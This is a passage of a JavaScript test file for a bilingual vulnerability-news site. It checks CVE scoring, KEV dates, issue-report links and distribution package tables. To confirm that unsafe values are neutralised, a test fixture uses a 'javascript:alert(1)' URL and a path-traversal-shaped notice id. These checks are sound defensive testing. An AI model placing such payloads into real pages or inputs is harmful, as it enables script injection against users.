  assert.deepEqual(usableFixes({ fixes: 'x' }), []);
});

test('the mistake report fills the issue form with both titles and the link the visitor saw', () => {
  const i = { id: 'CVE-2026-1', brief: { text: 'brief' }, summary: { ko: { title: '요약' }, en: { title: 'Summary' } } };
  const url = new URL(reportUrl(i, 'ko', 'https://patchticker.com/i/CVE-2026-1', 'CVE-2026-1'));
  assert.equal(url.origin + url.pathname, 'https://github.com/dwamaker/PatchTicker/issues/new');
  assert.equal(url.searchParams.get('title'), '[오류 제보 / Mistake] CVE-2026-1: 요약');
  const body = url.searchParams.get('body').split('\n');
  assert.deepEqual(body.slice(0, 4), ['사건 / Incident: CVE-2026-1', '제목: 요약', 'Title: Summary', '링크 / Link: https://patchticker.com/i/CVE-2026-1']);
  assert.equal(new URL(reportUrl(i, 'en', 'x', 'CVE-2026-1')).searchParams.get('title'), '[오류 제보 / Mistake] CVE-2026-1: Summary');
});

test('a mistake report for an Incident without a CVE names it by its page slug, not its whole source URL', async () => {
  const i = { id: 'https://www.bleepingcomputer.com/news/security/nikke/', cves: [], brief: { text: 'brief' }, summary: { ko: { title: '요약' }, en: { title: 'Summary' } } };
  const url = new URL(reportUrl(i, 'ko', 'x', await slug(i.id)));
  assert.match(url.searchParams.get('title'), /^\[오류 제보 \/ Mistake\] u-[0-9a-f]{12}: 요약$/);
  assert.match(url.searchParams.get('body'), /^사건 \/ Incident: https:\/\/www\.bleepingcomputer\.com\/news\/security\/nikke\/$/m); // the body keeps the full id
});

test('the shared words hold the same keys in every language, each a non-empty text or a function', () => {
  const keys = (o, at = '') => Object.entries(o).flatMap(([k, v]) => (typeof v === 'object' ? keys(v, at + k + '.') : [at + k])).sort();
  assert.deepEqual(keys(WORDS.ko), keys(WORDS.en));
  assert.deepEqual(keys(WORDS.ko), keys(WORDS.ja));
  const filled = (o, lang, at = '') => Object.entries(o).forEach(([k, v]) => {
    if (typeof v === 'object') return filled(v, lang, at + k + '.');
    assert.ok(typeof v === 'function' || (typeof v === 'string' && v), `${lang} ${at}${k}`);
  });
  filled(WORDS.ko, 'ko');
  filled(WORDS.en, 'en');
  filled(WORDS.ja, 'ja');
  // The Board's 대처법 line and the Incident page say the same sentence when no fix is known.
  assert.equal(WORDS.ko.none, '아직 확인된 수정 버전이 없습니다. 아래 원문 링크를 확인하세요.');
  assert.equal(WORDS.en.none, 'No fixed version has been confirmed yet. Check the source links below.');
});

test('a pressed tag filters by its OS or Product pick, or searches a name with no Product, in both languages', () => {
  const i = { products: [{ id: 'openbsd:openssh', name: 'OpenSSH' }], summary: { products: ['OpenBSD OpenSSH', 'Microsoft Paint'],
    platforms: ['Linux'], devices: ['SonicWall TZ270'], ko: { names: ['OpenBSD OpenSSH', 'Windows 그림판'] }, en: { names: ['OpenBSD OpenSSH', 'Microsoft Paint'] } } };
  const paint = productsOf(i, 'en').find((p) => p.name === 'Microsoft Paint').id;
  assert.ok(paint.startsWith('name:'));
  assert.deepEqual(tagFilters(i, 'en'), [
    { name: 'Linux', kind: 'os', pick: 'os:linux' },
    { name: 'OpenBSD OpenSSH', kind: 'product', pick: 'openbsd:openssh' },
    { name: 'Microsoft Paint', kind: 'product', pick: paint },
    { name: 'SonicWall TZ270', kind: 'query', query: 'SonicWall TZ270' },
  ]);
  // The Korean name shown still gives the language-free id, so a filter works in either language.
  assert.deepEqual(tagFilters(i, 'ko').map((t) => [t.name, t.pick ?? t.query]),
    [['Linux', 'os:linux'], ['OpenBSD OpenSSH', 'openbsd:openssh'], ['Windows 그림판', paint], ['SonicWall TZ270', 'SonicWall TZ270']]);
  assert.deepEqual(tagFilters(i, 'en').map((t) => t.name), rowTags(i, 'en'));
  assert.deepEqual(tagFilters({}), []);
});

test("a tag's Board address applies that one filter and reads back to the same pick or search", () => {
  assert.equal(tagHash({ name: 'OpenSSH', kind: 'product', pick: 'openbsd:openssh' }), '#p=openbsd%3Aopenssh');
  assert.equal(tagHash({ name: 'Linux', kind: 'os', pick: 'os:linux' }), '#p=os%3Alinux');
  assert.equal(tagHash({ name: 'TZ270', kind: 'query', query: 'TZ270' }), '#q=TZ270');
  const i = { summary: { products: ['Microsoft Paint'], platforms: ['Windows'], devices: ['SonicWall TZ 270'], ko: { names: ['Windows 그림판'] } } };
  for (const tag of tagFilters(i, 'ko')) {
    const back = filterFromQuery(tagHash(tag).slice(1));
    assert.deepEqual([back.picks, back.query], tag.pick ? [[tag.pick], ''] : [[], tag.query]);
  }
});

test('a linked Incident is found at its row or its fold, and the page that holds it is drawn', () => {
  const row = (id) => ({ id });
  const items = [...Array.from({ length: 99 }, (_, k) => row(`r${k}`)), row('edge'), { fold: 'ibm 2026-11-04', incidents: [row('m1'), row('m2')] }];
  assert.deepEqual(linkedPlace(items, 'r3', 100), { index: 3, shown: 100 });
  assert.deepEqual(linkedPlace(items, 'edge', 100), { index: 99, shown: 100 }); // the last of the first page
  assert.deepEqual(linkedPlace(items, 'm2', 100), { index: 100, shown: 200 }); // a fold member counts at its fold's place
  assert.equal(linkedPlace(items, 'gone', 100), null);
});

// Three groups with the keys the Pipeline adds (tests/fixtures/board/step4-groups.json).
const STEP4 = JSON.parse(readFileSync(new URL('./fixtures/board/step4-groups.json', import.meta.url), 'utf8')).groups;
const [chrome, synology, fortios] = STEP4.map((g) => g.full);
// None of the new keys, the same CVEs.
const before = (i) => {
  const { cve_scores, kev_cves, top_cve, ...rest } = i;
  const { exploited_cves, ...summary } = i.summary;
  return { ...rest, summary };
};

test('a searched CVE that is not the first of its Incident is named, with its score and exploited state', () => {
  const line = (i, cve, lang) => cveLines(i, lang).find((l) => l.cve === cve).text;
  assert.equal(chrome.cves[0], 'CVE-2026-125350'); // the Lead: KEV-listed
  assert.deepEqual(searchedCve('CVE-2026-125345', chrome, 'ko'),
    { cve: 'CVE-2026-125345', text: line(chrome, 'CVE-2026-125345', 'ko'), cvss: 9.6, exploited: false }); // 악용 보고 없음
  assert.equal(searchedCve('chrome cve-2026-125345', chrome, 'en').text, 'A malicious web page can read parts of browser memory.');
  assert.deepEqual(searchedCve('CVE-2026-13672', synology, 'en'),
    { cve: 'CVE-2026-13672', text: line(synology, 'CVE-2026-13672', 'en'), cvss: synology.cve_scores['CVE-2026-13672'].cvss, exploited: false });
  assert.equal(searchedCve('CVE-2026-85101', synology, 'en').cvss, null); // no score yet
  // The Incident is exploited but its data names no CVE: nothing is said, never a wrong "No attacks reported".
  assert.equal(searchedCve('CVE-2026-125345', before(chrome), 'ko').exploited, null);
  assert.equal(searchedCve('CVE-2026-125345', { ...chrome, kev: false, kev_cves: {} }, 'ko').exploited, false); // the Summary names 125350
  assert.equal(searchedCve('CVE-2026-125350', { ...chrome, cves: [...chrome.cves].reverse() }, 'ko').exploited, true);
});

test('a searched CVE that leads, or a partial id, names nothing', () => {
  for (const query of ['', 'chrome', 'CVE-2026-125350', 'CVE-2026-12534', 'CVE-2026-1253455', 'CVE-2026-99999', 'xCVE-2026-125345']) {
    assert.equal(searchedCve(query, chrome, 'ko'), null, query);
  }
  assert.equal(searchedCve('CVE-2026-125345', { ...chrome, cves: ['CVE-2026-125345'] }, 'ko'), null);
});

test('each CVE says its own score and exploited state; only CVEs the Incident holds are named', () => {
  assert.deepEqual(exploitedCves(chrome), ['CVE-2026-125350']);
  assert.deepEqual(cveExploit(chrome, 'CVE-2026-125350'), { kind: 'kev', url: KEV_CATALOG });
  assert.equal(cveExploit(chrome, 'CVE-2026-125345'), null);
  assert.deepEqual(exploitedCves(synology), []);
  const told = { ...fortios, summary: { ...fortios.summary, exploited: true, exploited_source: 'https://example.com/attacks',
    exploited_cves: ['CVE-2026-126255', 'CVE-2026-1'] } };
  assert.deepEqual(exploitedCves(told), ['CVE-2026-126255']); // CVE-2026-1 is not this Incident's
  assert.deepEqual(cveExploit(told, 'CVE-2026-126255'), { kind: 'source', url: 'https://example.com/attacks' });
  assert.deepEqual(exploitedCves({ ...told, summary: { ...told.summary, exploited_source: '' } }), []); // the claim did not hold
  assert.equal(cveScore(fortios, 'CVE-2026-126254'), 8.1);
  assert.equal(cveScore(fortios, 'CVE-2026-126256'), null);
  assert.equal(scoreCve(chrome), 'CVE-2026-125345');
  assert.equal(scoreCve(synology), 'CVE-2026-76954');
  assert.equal(scoreCve({ ...chrome, top_cve: 'CVE-2026-1' }), null);
  assert.equal(scoreCve({ ...chrome, cves: ['CVE-2026-125345'] }), null); // one CVE needs no name
});

// Each attacked CVE beside its own KEV day: Movable Type showed the group's earliest day beside a CVE listed five
// days later.
const [MT1, MT2, MT3, MT4] = ['CVE-2026-139968', 'CVE-2026-144980', 'CVE-2026-154040', 'CVE-2026-150519'];
const movable = { id: MT2, cves: [MT1, MT2, MT3, MT4], kev: true, kev_date: '2026-12-23', kev_cves: { [MT2]: '2026-12-23', [MT1]: '2026-12-28' } };
const attackedText = (i) => attackedParts(i).map((p) => p.before + p.text).join('');
const toldOf = (...cves) => ({ exploited: true, exploited_source: 'https://example.com/attacks', exploited_cves: cves });

test('attacked CVEs of several KEV days stand each behind its own day, in the order of the Incident\'s CVEs', () => {
  assert.equal(attackedText(movable), ` · 2026-12-28\u00a0${MT1} · 2026-12-23\u00a0${MT2}`);
  assert.equal(attackedText({ ...movable, kev_cves: { ...movable.kev_cves, [MT4]: '2026-12-28' } }), ` · 2026-12-28\u00a0${MT1}, ${MT4} · 2026-12-23\u00a0${MT2}`);
  // the ids alone are ids (translate="no"), the days alone days
  assert.deepEqual(attackedParts(movable).map((p) => [p.id === true, p.day]), [[false, '2026-12-28'], [true, undefined], [false, '2026-12-23'], [true, undefined]]);
});

test('attacked CVEs of one KEV day, one CVE and an older document read as before', () => {
  assert.equal(attackedText({ ...movable, kev_cves: { [MT2]: '2026-12-23', [MT1]: '2026-12-23' } }), ` · 2026-12-23 · ${MT1}, ${MT2}`);
  assert.equal(attackedText({ ...movable, kev_cves: { [MT2]: '2026-12-23' } }), ` · 2026-12-23 · ${MT2}`);
  assert.equal(attackedText({ ...movable, cves: [MT2] }), ' · 2026-12-23');
  assert.equal(attackedText({ ...movable, kev_cves: undefined }), ' · 2026-12-23');
  assert.equal(attackedText({ ...movable, kev_cves: undefined, summary: toldOf(MT1, MT2) }), ` · 2026-12-23 · ${MT1}, ${MT2}`);
  assert.equal(attackedText({ ...movable, kev_cves: undefined, kev_date: undefined }), ''); // listed before the date was kept
  assert.equal(attackedText({ ...movable, kev: false, kev_cves: {}, summary: toldOf(MT1, MT2) }), ` · ${MT1}, ${MT2}`); // a source's attack has no day
  assert.deepEqual(attackedParts({ ...movable, kev: false, kev_cves: {} }), []);
});

test('an attacked CVE the source alone names stands without a day, after the listed ones', () => {
  const one = { ...movable, kev_cves: { [MT2]: '2026-12-23' } };
  assert.equal(attackedText({ ...one, summary: toldOf(MT2, MT3) }), ` · 2026-12-23\u00a0${MT2} · ${MT3}`);
  assert.equal(attackedText({ ...one, summary: toldOf(MT1, MT3) }), ` · 2026-12-23\u00a0${MT2} · ${MT1}, ${MT3}`); // the first CVE too: right behind the listing's words it would look listed
  assert.equal(attackedText({ ...movable, summary: toldOf(MT3) }), ` · 2026-12-28\u00a0${MT1} · 2026-12-23\u00a0${MT2} · ${MT3}`);
});

test('the one KEV day of a group is its leading CVE\'s own, else the group\'s; a refresh sees it change', () => {
  assert.deepEqual(exploitReason(movable), { kind: 'kev', date: '2026-12-28' });
  assert.equal(exploitReason({ ...movable, cves: [MT3, MT1, MT2] }).date, '2026-12-23'); // the leading CVE is not listed
  assert.equal(exploitReason({ ...movable, kev_cves: undefined }).date, '2026-12-23');
  assert.equal(exploitReason({ ...movable, cves: [MT1] }).date, '2026-12-23'); // one CVE: its document's day, as before
  // the leading CVE listed later leaves kev_date, the earliest, as it was: the row view still replaces the held one
  const held = { ...movable, kev_cves: { [MT2]: '2026-12-23' } };
  const row = { ...movable, rows: true };
  assert.equal(mergeIncidents([held], [row]).incidents[0], row);
  assert.equal(mergeIncidents([movable], [row]).incidents[0], movable);
});

test('the timeline does not say a KEV day again that the attacked CVEs\' row shows', () => {
  const steps = (i, date) => timelineSteps({ ...i, published: '2026-12-23T05:51:56Z', timeline: [{ point: 'kev_listed', date }] }).map((x) => x.date);
  assert.deepEqual(steps(movable, '2026-12-23'), []); // the earliest, though the leading CVE's is another
  assert.deepEqual(steps(movable, '2026-12-28'), []);
  assert.deepEqual(steps({ ...movable, kev_cves: { [MT1]: '2026-12-28' } }, '2026-12-23'), []); // kev_date itself, which the CVEs' own days replace
  assert.deepEqual(steps(movable, '2026-12-25'), ['2026-12-25']); // a day the row does not show stays
});

test('a document without the per-CVE keys names no CVE and marks none', () => {
  for (const i of [chrome, synology, fortios].map(before)) {
    assert.equal(scoreCve(i), null, i.id);
    assert.deepEqual(exploitedCves(i), [], i.id);
    assert.ok(i.cves.every((c) => cveScore(i, c) === null && cveExploit(i, c) === null), i.id);
  }
});

test('a row view and its full Incident agree on the top CVE and the row name', () => {
  for (const { full, row } of STEP4) {
    assert.equal(scoreCve(row), scoreCve(full), full.id);
    assert.deepEqual(cveHead(row.cves), cveHead(full.cves), full.id);
  }
});

test('a reordered row replaces a held full Incident', () => {
  // A row view as rows.json writes it: the full Incident's row fields (here the whole of it, marked rows).
  const full = chrome;
  const row = { ...full, rows: true };
  assert.equal(mergeIncidents([full], [row]).incidents[0], full); // nothing the row shows changed
  const held = before({ ...full, cves: [full.id, ...full.cves.filter((c) => c !== full.id)] }); // arrival order, no top CVE
  assert.equal(mergeIncidents([held], [row]).incidents[0], row);
  assert.equal(mergeIncidents([{ ...held, cves: full.cves }], [row]).incidents[0], row); // the top CVE alone arrived
  assert.equal(mergeIncidents([full], [{ ...row, top_cve: 'CVE-2026-125343' }]).incidents[0].top_cve, 'CVE-2026-125343');
});

test('the per-CVE words say the same in both languages', () => {
  assert.equal(WORDS.ko.scoreOf('CVE-2026-1'), 'CVE-2026-1의 점수');
  assert.equal(WORDS.en.scoreOf('CVE-2026-1'), 'Score of CVE-2026-1');
  assert.equal(WORDS.ko.kevSource, 'CISA KEV');
  assert.equal(WORDS.en.kevSource, 'CISA KEV');
});

// The Pipeline stamps public_date only when it is not the Published day; the site shows a valid day as is.
test('the Public date is shown as the Pipeline wrote it, and nothing for a missing or unreadable one', () => {
  assert.equal(publicDay({ public_date: '2026-11-06' }), '2026-11-06');
  for (const public_date of [undefined, '', '2026-11-06T22:17:21Z', 'soon', 20261106, null]) assert.equal(publicDay({ public_date }), '', String(public_date));
});

// The row's first Product's count of other Incidents in the last 30 days, linked to the Board filtered to it.
test('the other Incidents link names the first Product\'s count less the Incident itself, and filters the Board to it', () => {
  const i = { id: 'A', cves: ['A'], published: '2026-11-09T00:00:00Z', products: [{ id: 'acme:widget', name: 'Widget' }, { id: 'acme:gadget', name: 'Gadget' }] };
  const others = { since: '2026-10-17T12:00:00Z', counts: { 'acme:widget': 4, 'acme:gadget': 2 } };
  assert.deepEqual(productOthers(i, 'en', others), { n: 3, hash: '#p=acme%3Awidget' });
  // Published before the window: every counted one is another; first seen stands in for a missing Published time.
  assert.equal(productOthers({ ...i, published: '2026-10-01T00:00:00Z' }, 'en', others).n, 4);
  assert.equal(productOthers({ ...i, published: undefined, first_seen: '2026-10-01T00:00:00Z' }, 'en', others).n, 4);
  // A document without its window takes the Incident out, so the count is never too high.
  assert.equal(productOthers({ ...i, published: '2026-10-01T00:00:00Z' }, 'en', { counts: others.counts }).n, 3);
  // An operating system on the row first is skipped; the first Product decides even when only another one has a count.
  const linux = { ...i, summary: { platforms: ['Linux'], products: ['Widget', 'Gadget'] } };
  assert.deepEqual(productOthers(linux, 'ko', others), { n: 3, hash: '#p=acme%3Awidget' });
  assert.equal(productOthers(i, 'en', { ...others, counts: { 'acme:gadget': 9 } }), null);
  assert.equal(productOthers(i, 'en', { ...others, counts: { 'acme:widget': 1 } }), null); // only itself
  for (const doc of [undefined, null, {}, { counts: null }, { counts: 'x' }, { ...others, counts: { 'acme:widget': '3' } }, { ...others, counts: { 'acme:widget': 2.5 } }]) {
    assert.equal(productOthers(i, 'en', doc), null, JSON.stringify(doc));
  }
  // A device model named first is a search, not a Product: no link; nor for an inherited key.
  assert.equal(productOthers({ ...i, summary: { products: [], devices: ['TZ270'] }, products: [] }, 'en', others), null);
  assert.equal(productOthers({ ...i, products: [{ id: 'constructor', name: 'constructor' }] }, 'en', others), null);
});

test('the new words are in both languages', () => {
  assert.equal(WORDS.ko.publicDate, '공개일');
  assert.equal(WORDS.en.publicDate, 'Public date');
  assert.equal(WORDS.ko.productOthers(3), '최근 30일 동안 이 제품의 다른 사건 3건');
  assert.equal(WORDS.en.productOthers(3), '3 other Incidents of this product in the last 30 days');
  assert.equal(WORDS.en.productOthers(1), '1 other Incident of this product in the last 30 days');
});

// A group's condition that holds for some of its CVEs only opens with their ids. The ids become a mark in the Normal
// view and words in the Easy view.
test('a condition\'s CVE prefix is split into its ids and text, and anything else stays whole text', () => {
  const cves = ['CVE-2026-125343', 'CVE-2026-125349', 'CVE-2026-125350'];
  assert.deepEqual(conditionIds('CVE-2026-125343: the renderer process must first be compromised', cves),
    { ids: ['CVE-2026-125343'], text: 'the renderer process must first be compromised' });
  assert.deepEqual(conditionIds('CVE-2026-125343, CVE-2026-125349: 렌더러 프로세스가 먼저 장악된 경우', cves),
    { ids: ['CVE-2026-125343', 'CVE-2026-125349'], text: '렌더러 프로세스가 먼저 장악된 경우' });
  const whole = (entry) => assert.deepEqual(conditionIds(entry, cves), { ids: [], text: entry }, entry);
  whole('A user opens a crafted page'); // no prefix: as today
  whole('Windows: version 11'); // a colon inside an unprefixed entry
  whole('CVE-2026-999999: a CVE that is not the Incident\'s'); // not one of its ids: text, not dropped
  whole('CVE-2026-125343, CVE-2026-999999: one of two not the Incident\'s');
  whole('CVE-2026-125343:'); // nothing after the prefix
  whole('CVE-2026-125343 and CVE-2026-125349: not the collector\'s form');
  assert.deepEqual(conditionIds('CVE-2026-125343: x'), { ids: [], text: 'CVE-2026-125343: x' }); // no CVE list given
});

// The Distribution table, from the Pipeline's distro_rows and distro_credits (the two examples in
// fixtures/board/distro-case.json).
const DISTRO = JSON.parse(readFileSync(new URL('./fixtures/board/distro-case.json', import.meta.url), 'utf8'));

test('the Distribution table gives each row its release, package and state in words, and the credits as written', () => {
  const ko = distroTable(DISTRO.one, 'ko');
  assert.equal(ko.title, '배포판별 패키지 (3)');
  assert.deepEqual(ko.lines.map((l) => [l.label, l.package, l.state, l.ids]), [
    ['Ubuntu 24.04 LTS', 'openssh', '영향 없음', []], ['Ubuntu 24.04 LTS', 'openssh-ssh1', '수정 계획 없음', []],
    ['Alpine 3.24', 'openssh', '10.3_p1-r2에서 수정됨', []]]);
  assert.equal(ko.lines[2].url, 'https://security.alpinelinux.org/vuln/CVE-2026-123158');
  const en = distroTable(DISTRO.one, 'en');
  assert.equal(en.title, 'Distribution packages (3)');
  assert.deepEqual(en.lines.map((l) => l.state), ['not affected', 'will not be fixed', 'fixed in 10.3_p1-r2']);
  assert.deepEqual(en.credits, [
    { name: 'Debian Security Tracker', url: 'https://security-tracker.debian.org/tracker/', licence: '', licenceUrl: '' },
    { name: 'Ubuntu Security Notices (Canonical)', url: 'https://github.com/canonical/ubuntu-security-notices', licence: 'CC BY-SA 4.0', licenceUrl: 'https://creativecommons.org/licenses/by-sa/4.0/' }]);
  assert.equal(WORDS.ko.distroSources, '출처:');
  assert.equal(WORDS.en.distroSources, 'Sources:');
  assert.equal(WORDS.en.distroStates.not_fixed, 'not fixed yet');
  assert.equal(WORDS.ko.distroStates.not_fixed, '아직 수정 안 됨');
});

test('a grouped Incident keeps every differing version and names the CVEs only on a row that holds for some of them', () => {
  const en = distroTable(DISTRO.group, 'en');
  assert.deepEqual(en.lines.map((l) => [l.label, l.package, l.state, l.ids]), [
    ['Debian 12 (bookworm)', 'linux', 'fixed in 6.1.192-1', ['CVE-2026-99218']],
    ['Debian 12 (bookworm)', 'linux', 'fixed in 6.1.76-1', ['CVE-2024-1086']],
    ['Ubuntu 22.04 LTS', 'linux', 'fixed in 5.15.0-101.111', ['CVE-2024-1086']],
    ['Ubuntu 22.04 LTS', 'linux', 'not fixed yet', ['CVE-2026-99218']],
    ['Ubuntu 22.04 LTS', 'linux-hwe-6.2', 'will not be fixed', []]]);
});

test('a document without rows has no table, and an unknown or broken row never breaks it', () => {
  for (const i of [{ cves: ['A'] }, { cves: ['A'], distro_rows: [] }, { cves: ['A'], distro_rows: 'x' }, { cves: ['A'], distro_rows: [null, 3, {}] }]) {
    assert.equal(distroTable(i, 'en'), null, JSON.stringify(i));
  }
  const odd = distroTable({ cves: ['A'], distro_rows: [
    { label: 'RHEL 9', package: 'openssh', state: 'under_review', version: '', url: 'javascript:alert(1)' },
    { label: 'RHEL 8', package: 'openssh', state: 'fixed', version: '' }, // fixed with no version: the state as written
    { label: 'RHEL 7', package: 7, state: 'constructor' }, null], distro_credits: [{ name: 'Red Hat Security Data', url: 5 }, 'x'] }, 'en');
  assert.deepEqual(odd.lines.map((l) => [l.label, l.package, l.state]), [['RHEL 9', 'openssh', 'under_review'], ['RHEL 8', 'openssh', 'fixed'], ['RHEL 7', '', 'constructor']]);
  assert.deepEqual(odd.credits, [{ name: 'Red Hat Security Data', url: '', licence: '', licenceUrl: '' }]);
});

// A fixed Ubuntu row whose release and package have a regression notice (USN-N-k naming no CVE) carries `later`
// {version, notice}; the line says "later update: <version> (<notice>)", the notice linked to its Ubuntu page.
const LATER = { label: 'Ubuntu 24.04 LTS', package: 'exim4', state: 'fixed', version: '4.97-4ubuntu4.3', url: 'https://ubuntu.com/security/CVE-2026-1',
  later: { version: '4.97-4ubuntu4.4', notice: 'USN-8228-2' } };
test('a fixed row with a later update carries its version and its notice, linked; a row without one carries none', () => {
  const en = distroTable({ cves: ['CVE-2026-1'], distro_rows: [LATER, { ...LATER, later: undefined }] }, 'en');
  assert.deepEqual(en.lines[0].later, { version: '4.97-4ubuntu4.4', notice: 'USN-8228-2', url: 'https://ubuntu.com/security/notices/USN-8228-2' });
  assert.equal(en.lines[1].later, null);
  assert.equal(WORDS.en.distroLater, 'later update:');
  assert.equal(WORDS.ko.distroLater, '이후 업데이트:');
  assert.equal(WORDS.ja.distroLater, 'その後の更新:');
  for (const line of distroTable(DISTRO.one, 'ko').lines) assert.equal(line.later, null); // today's rows: as before
  // an id of another shape is text, never an address; no version, or not an object: no line
  const odd = distroTable({ cves: ['A'], distro_rows: [{ ...LATER, later: { version: '1', notice: 'USN-1/../x' } },
    { ...LATER, later: { notice: 'USN-8228-2' } }, { ...LATER, later: 'USN-8228-2' }] }, 'en');
  assert.deepEqual(odd.lines.map((l) => l.later), [{ version: '1', notice: 'USN-1/../x', url: '' }, null, null]);
});

// 수정 현황's distribution rows by distribution, the ones with a not-fixed row first, folding from seven rows; and the
// last line of 대처법.
import { DISTRO_FOLD, todoBlocks } from '../web/board.mjs';
const dr = (distro, label, state, extra = {}) => ({ distro, label, package: 'openssh', state, url: `https://t.example/${label.replace(/\W+/g, '-')}`,
  ...(state === 'fixed' ? { version: '1.0-1' } : {}), ...extra });
const many = (distro, n, state) => Array.from({ length: n }, (_, k) => dr(distro, `${distro} ${k + 1}`, state));
const unitOf = (rows, lang = 'ko', cves = ['CVE-1']) => detailSentences({ cves, distro_rows: rows }, lang).find((u) => typeof u !== 'string');
const opened = (rows) => unitOf(rows).groups.map((g) => `${g.name}${g.open ? '+' : '-'}`);
test('the distribution rows stand in groups by distribution, the not-fixed ones first, folding from seven rows', () => {
  const debian = [dr('Debian', 'Debian 13 (trixie)', 'fixed'), dr('Debian', 'Debian 12 (bookworm)', 'fixed')];
  const ubuntu = [dr('Ubuntu', 'Ubuntu 26.04 LTS', 'not_fixed'), dr('Ubuntu', 'Ubuntu 24.04 LTS', 'not_fixed'), dr('Ubuntu', 'Ubuntu 22.04 LTS', 'not_fixed'),
    dr('Ubuntu', 'Ubuntu 26.10', 'fixed')];
  const alpine = [dr('Alpine', 'Alpine 3.24', 'fixed'), dr('Alpine', 'Alpine 3.23', 'fixed'), dr('Alpine', 'Alpine 3.22', 'not_affected')];
  // the late Ubuntu beside a fixed Debian and Alpine: nine rows fold, the one distribution with a not-fixed row first and open
  const late = unitOf([...debian, ...ubuntu, ...alpine]);
  assert.equal(DISTRO_FOLD, 7);
  assert.deepEqual([late.fold, late.several, late.lead], [true, false, '배포판별 openssh 패키지:']);
  assert.deepEqual(late.groups.map((g) => [g.name, g.state, g.open]), [['Ubuntu', '아직 수정 안 됨 3건', true], ['Debian', '수정됨', false], ['Alpine', '수정됨', false]]);
  // each row its release (the distribution's name taken off its front), its state, its weight, in the rows' own order
  assert.deepEqual(late.groups[0].rows.map((r) => [r.label, r.state, r.cls]), [['26.04 LTS', '아직 수정 안 됨', 'nf'], ['24.04 LTS', '아직 수정 안 됨', 'nf'],
    ['22.04 LTS', '아직 수정 안 됨', 'nf'], ['26.10', '1.0-1에서 수정됨', '']]);
  assert.deepEqual(late.groups[2].rows.map((r) => [r.label, r.cls]), [['3.24', ''], ['3.23', ''], ['3.22', 'quiet']]);
  assert.deepEqual(late.groups[1].rows.map((r) => r.label), ['13 (trixie)', '12 (bookworm)']);
  assert.equal(late.groups[0].rows[0].url, 'https://t.example/Ubuntu-26-04-LTS');
  // six rows stand open (no fold), seven fold
  const six = unitOf([...ubuntu, ...debian]);
  assert.deepEqual([six.fold, six.groups.map((g) => g.open)], [false, [false, false]]);
  assert.equal(unitOf([...ubuntu, ...debian, alpine[0]]).fold, true);
  // folded: one or two distributions with a not-fixed row stand open, three or none all closed; the not-fixed ones first
  assert.deepEqual(opened([...many('A', 2, 'fixed'), ...many('B', 2, 'not_fixed'), ...many('C', 3, 'fixed')]), ['B+', 'A-', 'C-']);
  assert.deepEqual(opened([...many('A', 2, 'not_fixed'), ...many('B', 2, 'fixed'), ...many('C', 3, 'not_fixed')]), ['A+', 'C+', 'B-']);
  assert.deepEqual(opened([...many('A', 2, 'not_fixed'), ...many('B', 2, 'not_fixed'), ...many('C', 3, 'not_fixed')]), ['A-', 'B-', 'C-']);
  assert.deepEqual(opened([...many('A', 4, 'fixed'), ...many('B', 3, 'not_affected')]), ['A-', 'B-']);
  // a group's line: its not-fixed rows, else its will-not-fix rows, else fixed, else not affected; in the three languages
  const four = [...many('A', 2, 'not_fixed'), dr('A', 'A 9', 'wont_fix'), ...many('B', 2, 'wont_fix'), dr('B', 'B 9', 'fixed'),
    dr('C', 'C 1', 'fixed'), dr('C', 'C 2', 'not_affected'), dr('D', 'D 1', 'not_affected')];
  assert.deepEqual(['ko', 'en', 'ja'].map((lang) => unitOf(four, lang).groups.map((g) => g.state)), [
    ['아직 수정 안 됨 2건', '수정 계획 없음 2건', '수정됨', '영향 없음'],
    ['2 not fixed yet', '2 will not be fixed', 'fixed', 'not affected'],
    ['未修正 2件', '修正予定なし 2件', '修正済み', '影響なし']]);
  assert.deepEqual(unitOf(four).groups[1].rows.map((r) => r.cls), ['quiet', 'quiet', '']);
  // a label that does not start with its distribution's name, or is the name alone, stays whole
  const whole = unitOf([dr('Red Hat', 'RHEL 10', 'fixed'), dr('SUSE', 'openSUSE Tumbleweed', 'fixed'), dr('SUSE', 'SLES 16.0', 'fixed'), dr('Arch Linux', 'Arch Linux', 'fixed')]);
  assert.deepEqual(whole.groups.map((g) => [g.name, g.rows.map((r) => r.label)]), [['Red Hat', ['RHEL 10']], ['SUSE', ['openSUSE Tumbleweed', 'SLES 16.0']], ['Arch Linux', ['Arch Linux']]]);
  // several packages: each release with its package, the lead naming one to three and counting four or more
  const pkgs = (names) => names.map((p, k) => dr('Debian', `Debian ${13 - (k % 2)} (x)`, 'not_fixed', { package: p }));
  const two = unitOf(pkgs(['brotli', 'edk2']));
  assert.deepEqual([two.several, two.lead, two.groups[0].rows.map((r) => r.label)], [true, '배포판별 brotli, edk2 패키지:', ['13 (x) · brotli', '12 (x) · edk2']]);
  assert.deepEqual(['ko', 'en', 'ja'].map((lang) => unitOf(pkgs(['a', 'b', 'c', 'd', 'e']), lang).lead),
    ['배포판별 패키지 (5개):', 'Distribution packages (5):', 'ディストリビューション別パッケージ (5件):']);
  assert.deepEqual(['en', 'ja'].map((lang) => unitOf(pkgs(['a', 'b', 'c']), lang).lead), ['Distribution tracking for a, b, c:', 'ディストリビューション別の a、b、c パッケージ:']);
  // a row of some of a group's CVEs names them after its state; a later update rides on its row; the credits come along
  const ids = unitOf([dr('U', 'U 1', 'fixed', { cves: ['CVE-2'] }), dr('U', 'U 2', 'fixed', { cves: ['CVE-1', 'CVE-2'] }),
    dr('U', 'U 3', 'fixed', { later: { version: '1.0-2', notice: 'USN-1-2' } })], 'en', ['CVE-1', 'CVE-2']);
  assert.deepEqual(ids.groups[0].rows.map((r) => [r.ids, r.later]), [[['CVE-2'], null], [[], null], [[], { version: '1.0-2', notice: 'USN-1-2', url: 'https://ubuntu.com/security/notices/USN-1-2' }]]);
  assert.deepEqual(unitOf(DISTRO.one.distro_rows).credits, []);
  assert.equal(detailSentences({ cves: ['CVE-1'], ...DISTRO.one }, 'en').find((u) => typeof u !== 'string').credits[1].licence, 'CC BY-SA 4.0');
  // one row is a group too (its link and credit had only the fold before); no row, no unit
  assert.deepEqual(unitOf([dr('Debian', 'Debian 13 (trixie)', 'fixed')]).groups.map((g) => [g.name, g.state, g.rows.length]), [['Debian', '수정됨', 1]]);
  assert.equal(unitOf([]), undefined);
});

test('대처법 ends naming the distributions with a not-fixed row, under a mitigation only, never for a will-not-fix row', () => {
  const doc = (rows, mitigation = 'Update.') => ({ cves: ['CVE-1'], distro_rows: rows, summary: { ko: { mitigation }, en: { mitigation }, ja: { mitigation } } });
  const last = (i, lang = 'ko') => todoBlocks(i, lang).at(-1).p;
